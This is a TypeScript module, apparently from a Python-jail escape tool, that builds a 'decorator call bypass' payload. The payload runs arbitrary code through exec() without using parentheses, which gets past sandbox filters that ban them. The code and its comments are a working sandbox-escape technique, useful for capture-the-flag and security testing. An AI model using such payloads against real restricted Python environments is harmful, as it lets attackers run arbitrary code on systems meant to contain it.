import type { LimitationState, PayloadResult } from '../../types';
import type { GeneratorOptions, PayloadGenerator } from '../types';
import { escapePyString } from '../../utils/escapePyString';
import { codeUsesBuiltins } from '../../utils/pythonBuiltins';

/**
 * Decorator call bypass for jails that ban parentheses ().
 * Uses Python's decorator syntax to invoke functions without ():
 *
 *   @exec
 *   @lambda _: 'code'
 *   class X: pass
 *
 * The lambda wraps the user code as a string literal; @exec then calls
 * exec() with that string — all without typing a single pair of ().
 */
export const decoratorCallBypassGenerator: PayloadGenerator = {
  name: 'decoratorCallBypass',
  description:
    'Call functions without () using decorator syntax: @exec @lambda _: \'code\' class X:pass — '
    + 'the decorator chain calls the lambda (which wraps the user code as a string), '
    + 'then exec() on that string, completely avoiding parentheses. '
    + 'Useful when () is blocked or restricted by the jail.',
  category: 'advanced',
  generate: (code: string, limitations: LimitationState, _options?: GeneratorOptions): PayloadResult | null => {
    if (!code) return null;

    // Skip if builtins are blocked and user code requires them
    if (limitations.keywordBlacklist?.includes('__builtins__') && codeUsesBuiltins(code)) {
      return null;
    }

    const escaped = escapePyString(code);
    const payload = `@exec\n@lambda _: '${escaped}'\nclass X:pass`;

    if (limitations.maxLength > 0 && payload.length > limitations.maxLength) return null;

    return {
      payload,
      technique: 'Decorator Call Bypass',
      category: 'advanced',
    };
  },
};
